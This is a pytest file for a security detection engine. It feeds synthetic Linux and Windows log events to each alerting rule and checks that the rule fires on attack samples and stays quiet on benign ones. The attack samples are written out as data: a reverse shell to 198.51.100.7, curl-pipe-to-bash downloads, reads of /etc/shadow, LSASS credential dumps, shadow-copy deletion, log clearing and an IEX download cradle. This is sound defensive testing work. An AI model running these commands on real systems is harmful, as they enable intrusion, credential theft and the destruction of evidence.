"""Every alerting single-event rule fires on its 'hit' samples and stays quiet on its 'miss' samples."""
import pytest

from minisoc.engine import Correlation, load_engine

T = "2026-12-27T10:00:00.000000+00:00"
ENGINE = load_engine()


def lin(cmd, image=None, user="alice"):
    return {"timestamp": T, "host": "lab", "logsource": {"product": "linux", "service": "auditd",
            "category": "process_creation"}, "Image": image or "/usr/bin/" + cmd.split()[0],
            "CommandLine": cmd, "User": user}


def sudo(cmd=None, outcome="success", reason=None, user="alice"):
    ev = {"timestamp": T, "host": "lab", "logsource": {"product": "linux", "service": "sudo"},
          "event_action": "sudo_command", "outcome": outcome, "user": user, "reason": reason}
    if cmd:
        ev.update(CommandLine=cmd, Image=cmd.split()[0], User=user)
        if outcome == "success":
            ev["logsource"] = {**ev["logsource"], "category": "process_creation"}
    return ev


def win(cmd, image, **extra):
    return {"timestamp": T, "host": "WIN10", "logsource": {"product": "windows", "service": "sysmon",
            "category": "process_creation"}, "EventID": 1, "Image": image, "CommandLine": cmd,
            "User": "WIN10\\bob", **extra}


def winsec(eid, **f):
    return {"timestamp": T, "host": "WIN10", "logsource": {"product": "windows", "service": "security"},
            "EventID": eid, **f}


def ps(text):
    return {"timestamp": T, "host": "WIN10", "logsource": {"product": "windows", "service": "powershell",
            "category": "ps_script"}, "EventID": 4104, "ScriptBlockText": text}


SYS32 = "C:\\Windows\\System32\\"
PS = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"

SAMPLES = {
    "sudo_denied": (
        [sudo("/bin/bash", "failure", "user NOT in sudoers"), sudo("/bin/ls", "failure", "3 incorrect password attempts")],
        [sudo("/bin/true", "failure", "a password is required"), sudo("/usr/bin/dnf update")]),
    "sudo_root_shell": (
        [sudo("/bin/bash"), sudo("/usr/bin/su -"), sudo("/bin/bash -i")],
        [sudo("/usr/bin/bash -c 'dnf update'"), sudo("/usr/bin/dnf install bash"),
         sudo("/bin/bash", "failure", "user NOT in sudoers")]),  # denied: no shell was opened
    "shadow_file_access": (
        [lin("cat /etc/shadow", "/usr/bin/cat"), sudo("/usr/bin/cp /etc/shadow /tmp/s")],
        [lin("cat /etc/passwd", "/usr/bin/cat")]),
    "pipe_to_shell": (
        [lin("sh -c curl -s http://198.51.100.7/x | bash", "/usr/bin/sh"),
         lin("bash -c wget -qO- http://x/i.sh | sudo sh", "/usr/bin/bash")],
        [lin("curl -s http://x/data.json | jq .", "/usr/bin/curl"), lin("curl -o out.sh http://x/i.sh")]),
    "download_to_temp": (
        [lin("curl -s -o /tmp/.x http://198.51.100.7/x"), lin("wget -O /dev/shm/k http://x/k")],
        [lin("curl -o /home/alice/report.pdf http://x/r.pdf"), lin("cp /tmp/a -o /tmp/b", "/usr/bin/cp")]),
    "reverse_shell": (
        [lin("bash -c bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "/usr/bin/bash"),
         lin("nc -e /bin/sh 198.51.100.7 4444", "/usr/bin/nc"),
         lin("python3 -c import pty;pty.spawn('/bin/sh')", "/usr/bin/python3")],
        [lin("nc -zv 10.0.0.5 22", "/usr/bin/nc"), lin("ls /dev", "/usr/bin/ls")]),
    "base64_decode_exec": (
        [lin("sh -c echo Y3VybCBodHRwOi8veA== | base64 -d | bash", "/usr/bin/sh"),
         lin("bash -c {echo,Y3VybA==}|{base64,-d}|{bash,-i}", "/usr/bin/bash")],
        [lin("base64 -d backup.b64 > backup.tar", "/usr/bin/base64")]),
    "cron_persistence": (
        [lin("crontab -e", "/usr/bin/crontab"), lin("crontab /tmp/c", "/usr/bin/crontab"),
         lin("cp evil /etc/cron.d/update", "/usr/bin/cp")],
        [lin("crontab -l", "/usr/bin/crontab"), lin("cat /etc/crontab", "/usr/bin/cat")]),
    "linux_user_created": (
        [lin("useradd -m backdoor", "/usr/sbin/useradd"), lin("usermod -aG wheel backdoor", "/usr/sbin/usermod")],
        [lin("usermod -s /bin/zsh alice", "/usr/sbin/usermod"), lin("id backdoor", "/usr/bin/id")]),
    "ssh_authorized_keys_modified": (
        [lin("tee -a /root/.ssh/authorized_keys", "/usr/bin/tee"),
         lin("sh -c echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys", "/usr/bin/sh")],
        [lin("cat /home/alice/.ssh/authorized_keys", "/usr/bin/cat")]),
    "log_or_history_cleared": (
        [lin("rm -f /home/alice/.bash_history", "/usr/bin/rm"), lin("truncate -s 0 /var/log/secure", "/usr/bin/truncate"),
         lin("journalctl --vacuum-time=1s", "/usr/bin/journalctl"), lin("bash -c history -c", "/usr/bin/bash")],
        [lin("rm -rf /home/alice/build", "/usr/bin/rm"), lin("less /var/log/messages", "/usr/bin/less")]),
    "encoded_powershell": (
        [win("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", PS),
         win("powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", PS),
         win("updater.exe -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", "C:\\Users\\bob\\updater.exe", OriginalFileName="PowerShell.EXE")],
        [win("powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup.ps1", PS),
         win("powershell.exe -e short", PS)]),
    "certutil_download": (
        [win("certutil.exe -urlcache -split -f http://198.51.100.7/a.exe a.exe", SYS32 + "certutil.exe")],
        [win("certutil.exe -hashfile setup.exe SHA256", SYS32 + "certutil.exe")]),
    "shadow_copy_deletion": (
        [win("vssadmin.exe Delete Shadows /All /Quiet", SYS32 + "vssadmin.exe"),
         win("wmic shadowcopy delete", SYS32 + "wbem\\wmic.exe")],
        [win("vssadmin.exe list shadows", SYS32 + "vssadmin.exe")]),
    "lsass_dump": (
        [win("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full", SYS32 + "rundll32.exe"),
         win("procdump64.exe -accepteula -ma lsass.exe l.dmp", "C:\\t\\procdump64.exe")],
        [win("procdump64.exe -ma chrome.exe c.dmp", "C:\\t\\procdump64.exe")]),
    "security_log_cleared": ([winsec(1102)], [winsec(4624)]),
    "windows_user_created": ([winsec(4720, TargetUserName="svc_backup")], [winsec(4722)]),
    "scheduled_task_created": (
        [win("schtasks.exe /Create /SC ONLOGON /TN Updater /TR C:\\Users\\Public\\u.exe", SYS32 + "schtasks.exe")],
        [win("schtasks.exe /Query /TN Updater", SYS32 + "schtasks.exe")]),
    "suspicious_powershell_script": (
        [ps("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')"),
         ps("Invoke-Mimikatz -DumpCreds")],
        [ps("Get-ChildItem C:\\Logs | Remove-Item -Recurse")]),
}

SINGLE = {r.name: r for r in ENGINE.alerting_rules if not isinstance(r, Correlation)}


def test_every_alerting_rule_has_samples():
    assert set(SINGLE) == set(SAMPLES)


def test_rule_set_is_complete_and_tagged():
    assert len(ENGINE.alerting_rules) >= 20
    for r in ENGINE.alerting_rules:
        assert r.mitre, f"{r.title} has no ATT&CK technique tag"
        assert r.level in ("low", "medium", "high", "critical") and r.id and r.name


@pytest.mark.parametrize("name", sorted(SAMPLES))
def test_rule_hits_and_misses(name):
    hits, misses = SAMPLES[name]
    rule = SINGLE[name]
    for e in hits:
        assert rule.matches(e), f"{name} should match {e.get('CommandLine') or e.get('EventID')}"
    for e in misses:
        assert not rule.matches(e), f"{name} should NOT match {e.get('CommandLine') or e.get('EventID')}"
